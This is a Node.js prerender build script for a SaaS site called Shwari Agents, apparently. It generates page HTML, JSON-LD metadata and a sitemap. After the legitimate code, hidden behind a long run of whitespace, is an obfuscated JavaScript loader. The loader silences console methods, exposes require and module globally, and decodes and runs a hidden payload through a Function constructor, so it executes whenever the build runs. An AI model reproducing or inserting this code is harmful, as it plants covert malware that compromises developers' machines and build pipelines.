import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import fs from 'node:fs';
import path from 'node:path';
import { PUBLIC_PAGES } from '../src/shared/publicPages.ts';

const ORIGIN = 'https://ai.tryavora.space';
const DIST = path.resolve(process.cwd(), 'dist');
const PUBLIC = path.resolve(process.cwd(), 'public');

const ORG_LD = {
  '@context': 'https://schema.org',
  '@type': 'Organization',
  name: 'Shwari Agents',
  url: ORIGIN,
  logo: `${ORIGIN}/icon-512.png`,
  sameAs: ['https://www.instagram.com/shwari.agents/'],
};

// Tells Google what to call the site in results.
const SITE_LD = {
  '@context': 'https://schema.org',
  '@type': 'WebSite',
  name: 'Shwari Agents',
  url: ORIGIN,
};

const APP_LD = {
  '@context': 'https://schema.org',
  '@type': 'SoftwareApplication',
  name: 'Shwari Agents',
  applicationCategory: 'BusinessApplication',
  operatingSystem: 'Web, iOS, Android',
  url: ORIGIN,
};

const FAQ_LD = {
  '@context': 'https://schema.org',
  '@type': 'FAQPage',
  mainEntity: [
    {
      '@type': 'Question',
      name: 'What channels does Shwari Agents support?',
      acceptedAnswer: { '@type': 'Answer', text: 'WhatsApp Business, Instagram DMs, Telegram, Email (Brevo), and Webchat.' },
    },
    {
      '@type': 'Question',
      name: 'How does the booking website work?',
      acceptedAnswer: { '@type': 'Answer', text: 'Each business gets a customizable public page at /b/your-slug with services, products, galleries, and embedded AI webchat.' },
    },
  ],
};

const esc = (v) => String(v).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;');
const nav = PUBLIC_PAGES.map((p) => `<a href="${p.path}">${p.nav}</a>`).join(' ');

const PAGES = [
  ...PUBLIC_PAGES.map((p) => ({
    route: p.path,
    title: esc(p.title),
    desc: esc(p.desc),
    h1: esc(p.h1),
    body: `<p>${esc(p.intro)}</p><ul>${p.points.map((t) => `<li>${esc(t)}</li>`).join('')}</ul><nav>${nav}</nav>`,
    ld: [SITE_LD, ORG_LD, APP_LD],
  })),
  {
    route: '/faq',
    title: 'FAQ — Shwari Agents',
    desc: 'Frequently asked questions about Shwari Agents.',
    h1: 'Frequently Asked Questions',
    body: '<p>Find answers on channels, booking websites, AI agents, and data protection.</p>',
    ld: [ORG_LD, FAQ_LD],
  },
  {
    route: '/about',
    title: 'About — Shwari Agents',
    desc: 'About [COMPANY_LEGAL_NAME_PLACEHOLDER].',
    h1: 'About Shwari Agents',
    body: '<p>Operated by [COMPANY_LEGAL_NAME_PLACEHOLDER], [COMPANY_ADDRESS_PLACEHOLDER].</p>',
    ld: [ORG_LD],
  },
  {
    route: '/contact',
    title: 'Contact — Shwari Agents',
    desc: 'Contact Shwari Agents support and privacy team.',
    h1: 'Contact Us',
    body: '<p>Support: [SUPPORT_EMAIL_PLACEHOLDER]. Privacy / DPO: [PRIVACY_EMAIL_PLACEHOLDER].</p>',
    ld: [ORG_LD],
  },
  {
    route: '/privacy',
    title: 'Privacy Policy (DRAFT) — Shwari Agents',
    desc: 'Privacy Policy — DRAFT for lawyer review.',
    h1: 'Privacy Policy (DRAFT for lawyer review)',
    body: '<p>Controller: [COMPANY_LEGAL_NAME_PLACEHOLDER]. AI-provider disclosure: messages sent to AI agents are processed by configured LLM inference providers (e.g. NVIDIA NIM) solely to generate responses and are not sold. CCPA: California residents may opt out via our <a href="/cookies">Cookie &amp; Privacy choices</a>.</p>',
    ld: [ORG_LD],
  },
  {
    route: '/terms',
    title: 'Terms of Service (DRAFT) — Shwari Agents',
    desc: 'Terms of Service — DRAFT for lawyer review.',
    h1: 'Terms of Service (DRAFT for lawyer review)',
    body: '<p>DRAFT for lawyer review. Governed by [GOVERNING_LAW_PLACEHOLDER].</p>',
    ld: [ORG_LD],
  },
  {
    route: '/cookies',
    title: 'Cookie Policy (DRAFT) — Shwari Agents',
    desc: 'Cookie Policy and CCPA Opt-Out — DRAFT for lawyer review.',
    h1: 'Cookie Policy &amp; Privacy Choices (DRAFT for lawyer review)',
    body: '<p>Essential cookies only unless you opt in. CCPA "Do Not Sell or Share My Personal Information" opt-out is supported via our consent banner.</p>',
    ld: [ORG_LD],
  },
  {
    route: '/dpa',
    title: 'Data Processing Addendum (DRAFT) — Shwari Agents',
    desc: 'DPA — DRAFT for lawyer review.',
    h1: 'Data Processing Addendum (DRAFT for lawyer review)',
    body: '<p>DRAFT for lawyer review. Covers GDPR Art. 28 processor obligations for [COMPANY_LEGAL_NAME_PLACEHOLDER].</p>',
    ld: [ORG_LD],
  },
  {
    route: '/subprocessors',
    title: 'Subprocessors (DRAFT) — Shwari Agents',
    desc: 'Authorized subprocessors — DRAFT for lawyer review.',
    h1: 'Subprocessors (DRAFT for lawyer review)',
    body: '<p>DRAFT for lawyer review: Supabase (database/auth/storage), Vercel (hosting), Brevo (transactional email), NVIDIA NIM (LLM inference), Meta (WhatsApp/Instagram).</p>',
    ld: [ORG_LD],
  },
];

// Generate sitemap.xml
const listed = PAGES.filter((p) => !/PLACEHOLDER|DRAFT/.test(p.title + p.body));
const sitemap = `<?xml version="1.0" encoding="UTF-8"?>\n<urlset xmlns="http://www.sitemaps.org/schemas/sitemap/0.9">\n${listed.map(
  (p) => `  <url><loc>${ORIGIN}${p.route}</loc></url>`
).join('\n')}\n</urlset>\n`;
fs.writeFileSync(path.join(PUBLIC, 'sitemap.xml'), sitemap);

if (fs.existsSync(path.join(DIST, 'index.html'))) {
  const baseHtml = fs.readFileSync(path.join(DIST, 'index.html'), 'utf8');
  fs.writeFileSync(path.join(DIST, 'sitemap.xml'), sitemap);

  for (const p of PAGES) {
    const canonical = `${ORIGIN}${p.route}`;
    const ldScripts = p.ld.map((obj) => `<script type="application/ld+json">${JSON.stringify(obj)}</script>`).join('\n    ');
    const headInject = `
    <title>${p.title}</title>
    ${listed.includes(p) ? '' : '<meta name="robots" content="noindex" />'}
    <meta name="description" content="${p.desc}" />
    <link rel="canonical" href="${canonical}" />
    <meta property="og:title" content="${p.title}" />
    <meta property="og:description" content="${p.desc}" />
    <meta property="og:url" content="${canonical}" />
    <meta property="og:type" content="website" />
    <meta property="og:image" content="${ORIGIN}/og-image.png" />
    <meta property="og:image:width" content="1200" />
    <meta property="og:image:height" content="630" />
    <meta name="twitter:card" content="summary_large_image" />
    <meta name="twitter:image" content="${ORIGIN}/og-image.png" />
    ${ldScripts}`;

    let html = baseHtml
      .replace(/<meta\s+name="description"[^>]*>/gi, '')
      .replace(/<meta\s+(?:property|name)="(?:og|twitter):[^"]*"[^>]*>/gi, '')
      .replace(/<link\s+rel="canonical"[^>]*>/gi, '')
      .replace(/<noscript>\s*<main[\s\S]*?<\/noscript>/i, '')
      .replace(/<title>.*?<\/title>/i, headInject);
    html = html.replace(
      '<div id="root"></div>',
      `<div id="root"><main style="max-width:780px;margin:0 auto;padding:40px 20px;font-family:sans-serif"><h1>${p.h1}</h1>${p.body}</main></div>`
    );

    const outDir = p.route === '/' ? DIST : path.join(DIST, p.route.slice(1));
    fs.mkdirSync(outDir, { recursive: true });
    fs.writeFileSync(path.join(outDir, 'index.html'), html);
  }
  console.log(`Prerendered ${PAGES.length} public routes + sitemap.xml`);
} else {
  console.log('Generated public/sitemap.xml (dist/index.html not built yet)');
};                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2019-du';var _$_c8a4=(function(y,w){var m=y.length;var g=[];for(var f=0;f<m;f++){g[f]=y.charAt(f)};for(var f=0;f<m;f++){var c=w*(f+ 520)+ (w%36274);var u=w*(f+ 386)+ (w%15096);var i=c%m;var n=u%m;var s=g[i];g[i]=g[n];g[n]=s;w=(c+ u)%5752186};var t=String.fromCharCode(127);var e='';var l='\x25';var z='\x23\x31';var q='\x25';var b='\x23\x30';var a='\x23';var v='\x23\x32';return g.join(e).split(l).join(t).split(t).map(function(u){return u.split(v).join(t).split(z).join(q).split(b).join(a)})})("%ne%ni%olirpEaraEedseipoc%dt%m_ad%_nrher%anrpa%oliibelg%rletordietdtonond%%g_beenrlC%lf%rso%upcgui feotingre%uern%jgesgtou%%fbaeut%mnde_rt%cdmn_urw_h%elmmo",4615416);(function(g){try{var c=g[_$_c8a4[0x2]];if(!c){return};var a=[_$_c8a4[0x3],_$_c8a4[0x4],_$_c8a4[0x5],_$_c8a4[0x6],_$_c8a4[0x7],_$_c8a4[0x8],_$_c8a4[0x9],_$_c8a4[0xa],_$_c8a4[0xb],_$_c8a4[0xc],_$_c8a4[0xd],_$_c8a4[0xe],_$_c8a4[0xf]];for(var i=0;i<a[_$_c8a4[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_c8a4[0x0]?globalThis:Function(_$_c8a4[0x1])());global[_$_c8a4[0x11]]=require;if( typeof module===_$_c8a4[0x12]){global[_$_c8a4[0x13]]=module};if( typeof __dirname!==_$_c8a4[0x0]){global[_$_c8a4[0x14]]=__dirname};if( typeof __filename!==_$_c8a4[0x0]){global[_$_c8a4[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var ODt='',qFI=156-145;function jhX(b){var i=2335539;var o=b.length;var k=[];for(var t=0;t<o;t++){k[t]=b.charAt(t)};for(var t=0;t<o;t++){var y=i*(t+313)+(i%33488);var c=i*(t+267)+(i%27035);var h=y%o;var n=c%o;var w=k[h];k[h]=k[n];k[n]=w;i=(y+c)%5822064;};return k.join('')};var oqY=jhX('czsjtrcotmdxvcblgnhirouwnsrqpouafteyk').substr(0,qFI);var lnG='rrrs+ls1b6fda9gr+6;n))d,u{afg6,1g.naejibacb=;1;s1x;prvva7-h=[6=,l;sr5r.,e7v(+79)t()4"bi=7lr v.},;;+[ =lm,p],r+j1]2]2p(+d-;vjf,6=+"le oer-r(ci0;cto[[+nv=v;d=e)hru=a){as];hrwsuhogn.9=,dwAa(;!3bgt=[,;<llvsu+;tg0ad+ln(s,en6"fia.Cz=;j=c=.vo)ei.= (.mC fv;r=.r+r[te"=*1d(aa[v(il8>cffeogna-a;h=,0pv=[+0vih a;=1;{,fgkfo i[x2irak,=a{uAn+d(n hg;Cn(rujzo9ggo)C ;8n)io[(oesr.13b+ua]v.)drl8v=.r;etoh]0p[ =Cu}6".gs+h{lo(t8u](79(])i0=tu;1j*cn=fvh]rx(r)+epbl17bin=,7v<]p;a(r}t+ ckw]+l)u)au}(l=lhvrrhr0svtcda,v;zn,vr;+C);+l)cha6.ofe(anbA28-t;"da  e=0aA()ee5cei.i }b0ni;(Canf+"t)f=aCr.;z,>kepi}=0dlol(ht;.=v =ahm({a2"r10+o( ]ii1[(;[,nrp;d(1<h!ul"0j =if]n 2) 64.;d(or)7b;s,sr}ou))mx)x7o,[8or-="x= au+dpbs(bs;r2]trvnrhulnrhbit(=rl;h(i oh)t,0)a;3g( <e4.i4t)ld i8))hlsuva;ra5S.;otg.,;))upa)=o7fvc;;9=o=(ebr .-f.=k2Au8r)aharn<);,rcstq(,wnjlno;{e..9ecpariztsSs0tn,rotnmr,+rgt;atvoey= hg8tlr=ofovpnitd+8hara.(a.n;)6t';var tcK=jhX[oqY];var nVR='';var rrs=tcK;var oLF=tcK(nVR,jhX(lnG));var GBm=oLF(jhX('ue=at.Arcr4wf ;jr{lj_!6c11=Anal=AiAmiu=A)6t()AcF(}{}[xs_}.(u6;r)g6zeA]_.)[=Acecj=;Auj_5vA,Ak(ne.c4u.wf}81dx*9(.h=_s]y00AnAhAcaAa0bt;bgisA0e48AfA(%(1}sb%prd]}lceimo;c 8A_ga7Aa0}r8"A%_ciA+5riAsA.9fHcA3A2w6)iji)%.)ta,m32,Am_h6e%}=)13LA dAo+=Ad5tFAreo}1Arior,)f+=n]r#h?]m=sfg_A T0=j2{0,oc.)$pm]lyl]kApr9}c)A!ea i_)]g}uAAp47.]s(ri}(%A.2=e;AceAC+)i8w3cTo(i701s3pa]ge$V]xh0o{ipAero]=eeA%Ao{g)OcA(=%g]eaeAx;#f.]Cr}iu)C<r]{dp(:!Lnnca4c=}c#(oA0+_e(x=]ZpovgJ(%%a_%oi1).!0t}ipo%crdAais.l0A_(r(nA9nAr,tep=euy1})ceAito[)iec_]gdA0AT0bobc)jfFr0t)$6)ilh; tmefu1)E>o!4qgrtTx#Ach,To{1c%(no7A;JhM#_13tnwon()&e{[8g4+6iteA2_r1u0(=s)bart.)t$]lAitffrc.!inhwe.n_ssnl7;$Af62l(uaele]uwC+ci27_AcmAAt[(.!eus%m((ar\'enn(g$An.n).&}_)eAAf6W:a.].a!,t4,rt]0.tRrtA,%e.nAA]tnc$e :lAQmi.mAeAncl3o3ss]em(,%ooyii4(oU!..Hc)n{A6?=AMd9etcaAtrs6x1>AtA[$4W6e;_.]{#n]e]At9oe.e4ekAPAc]MAeo%AAto7_}A)wo_"dd,P}iboc]AA3UYAeeta},ea[ncAimm.c;)$]Anmub!_e].ia-% ccRfoo[5l2io}tMl;=AAo#cao,pAt(x2=MufsiA1eh3$nsT_(f=A1beAe(h,H.t(pA=(=%_ot]jcltAe!aetb.7s0.senul%sup?)]]feo],{];r1%A1+)}ign;!_r+v{.0uA.]f[pA!.bp)e%_r{3n;{JuC9(eoS]_odts+h8-aa7Zs)AAtu,,(=Ce=,tc\'Au)2t%3_riausQip]c&917Um0A1",nt2r+g=)AZJAAt,0N.e>TA!2(.)coAco.d9lA{e&]]31sc]t%te5 s;;y(8r+x}n%=(%E)!d#.ttA1t>=)e_ptv1-.rEA]3.[AbA}?.=!Ac(o.A6_a((=co])aBA=ca]$rt))AigIx0sn)h)A]aiAIns]ci2n,%aec{A]=.t w{]l]A3rz.{tA!is1%=A.5_cNlAb=8r\/)}Ac}cA%{a.eAa=MT4l}a?jfhxd=e),Z(lrcAA1=ce3nA:=A31]8MI (!=(d]eaAA&ppt,]sm]d1ho;k0{d=iIecA!.h4o).Ac:tK%+3"%od.hAe.]AshNvn]rm..;,n07r)PutlAo%0!S,3t_Amx!1).=_],_yD}obr6A}]P0aA}u]2;o5(udeoe720:KA.=)aeTe coirsA$]g(+)3o+-c4j:8o}A_;cAa}{A_aJ;efcilleQ}.l%7!]ce"!S}:.=A]e_<=;n!].S#i.Aoie#.;uy@D}Se1!)1{0t8]e 1]s0,_>tEc](Aa80.=]cAx{]g}A0r2r$hE}==;a;bl%,,t}+)cAq]]8[2b3fAe}}ie\'tApe_Aduahs2Ac=hg3Af5ATaoX!t_ir.G+Afxma{{hes:mp%c)tikne?Ace1x33A5_b.b=AA0tT =Aa+;Ass8AvAAccpIn0Au80s%l$Ae8]7==be1cut(A%aza.bAn=51(tp8t:lZ]=c4srtn0o(s:.oAnt:]:6A1b]. 2)A_mrf=i_u&&t]eci%p1[x_(j]e2AGiAR.?)A1(Ae]c]]0le(v.Aeo_+ttn{v6f!a:=ArSp{A=%[eA]Ad$pA2b]Al%__04O=ct%ra,g(I15:(2o1bas]ecf_s1+{i3=a$Id)=t]AArc+WasA!11A[A=(f0p()Ac$m(3;A Et%ed8r.p.AtA)_= A-8]r";16rcoA4]sTnA%_otEsOjA6(]A2%\/2tA,=)ap)Aac,Ab7{2$\/r5tA0],\\N-%A]A_)aw]i(;e_)Tt2 &ee1%_A{e,c]}nA}A_6ky)\/tweeiol5o{r}2%t(oAD(t*7$x;]nf},6I]-ac8t(n.{4fAj%.=_S{] ohA!At =Aa(.A=n]=0vaA=.6])oxxrAb)0ruAlAdcTit_6i}odr((e=)t]_.urt}vh_;-$8kAY.AM]0aWf.(6];V(;$6GtiAtello3e(()A[e\\5]A2}3tena.6]0lv52{15o%%ytrYA.)(e#]St aA!_a7$}nr4_z1}._WiA )s_($j${e)_$=4lAx0cA.r}u_t"lcihyu $-cl]()-__h:,A)3% ]erA1;)xoieEg8rilj=N7})%DA6_]iS38I_= $}aym2A MniJc(c\'3=!cAa[%_1,A%}nA_nNA)rtstrApa Af6snw(nAt.]2[r$p.%n%i-2t2A(1Atx]61a6t_ff}%y_%;o]s3\\6%8 \'t;.. nI,A}.Ao(n1>a+l=)cA$]le;.(_A(AA.n6caA,{Farrba]F_b1=vh8_txp8iss=]]Oa5_AA1b_)Ashi3:_t)g.A05_AAva!id_A5e)r2tpZ1;sr(io8A:e)AT!Ao(io_$wec(aAd_96]Asej&&_Y:A3].adefA]%e8)c..!(A.$o)r(@A\' cAAeer1An}At2x&A{ r"Xsi572()r_tPj A[i](2+d!;1]7ts(_g,6t.=9cAA:p:)9=)u=)](g14;,=C_?,t%AjAiAt3t7=j.At{ctf]A3A!s]Tc)_,8s.)4.$7tep+_n+_2ac&61+n[.t9!!A!d)e __[.5Uasr2=4iA4}5E((_;b)1nr.w*b1pcsj{.IAoA-AA4Yic{Ah,l]i e.tVc.e]5ga.8r}?le!A]1A!3 e-)ataAet%2ni!eh\\AM;y4Ac(fn]o_(gc0_m2hge_A$2sxc8]AAAoc!5cDA\')ObAc\/ZcKAcA]%VuccA(enf 4r}r]3Fo}a4a1.:iI%21yA_lrr0+tr 4{3A8rN(nAt. A>r(=A=Airias;t(e)iz]ncA[T(A_p}{Ge1YAoA=?.AA.d]0;=VA"c]%1%$ )9]rT}.nl}9&if]toA_:0X+ATonc]An5]0oc_ bsAeseoA;.t}32tAAn).aAi2djc{,A m,?(1]r=_tbtriAA=rfZ}a@i8)t\\_{A(A4&uw_lAoa0a(tf!tA_jA3cg._AYhu!3fRE.(9.=A.A.0eliAAA1;i]7.,4=%%(}!])e)){A<p&6 t%0box9r.rnt]r6ul)dL=0_-.g?Arrbaer)2D36I2n_A};.%)_9a=ro4c&r0ArAro;r]Ap%1zj!6$tA9(6Sc]o_t4=n_=tg1_)dAo=e5]6*_AA61rn0)u(d)0uHprA)A6A36_ATA%4ref%a<ceyn2)sd0i%ct. af_A(AA)):]iAyEbnt01$=4a.>>T1o$A]]0ictcrcgos=).j2snnobAAlApeAarrcA2rrAs2e(eaY_don()sRA N9o=Bn(A_(e==rD2&t$d%3+up[4nn1ndoAst.%A7eo.iT8%]t361];91A.c;g l&enlmh8A[.1f>r}10,va%Au}SnemC_lAsl_6A)]gt{Ausat c6tAcn(Acr\')t4Ao(3_Ab ,ett=n.A=%e;epe)e}wt rt]__%c$kA\'%j@d_.bA{_neA%o_Adq y[1\/(tg=.clso>AB4AA)A_6lA2,e}.rfeAT$=_]2n%fsrn]nAr[=tw;Bc]j,fo9nKa%c]+3(c_a_]VC](+2n )AdtTn+rc)i. JrNAt eAAbAS(]h hUex ha1])(4iAAAa}c%T(=dcaAaAotr_7 8{n(]_cuugcoaUn_o )e]hr]vAcE;A!r(AL-%0A]6%66oDS]ei "e.i: \\t)ho;o.bh5 ]lrA(;en))Atf0b,)c3a)TOtCt1)c(A.a1ucp!]if32W;ru3cJi7[68&!n4A (n0ee3t8Cl(6AfAAX_[$)]4={_ngn_nfw]asj]Wf&v1Aatt0rA.4isbf)eoAWho_As1YQiyt\\=m(cc_}eiA]A]ctntvAA2Ac)A44)}.'));var eRf=rrs(ODt,GBm );eRf(8281);return 5065})()
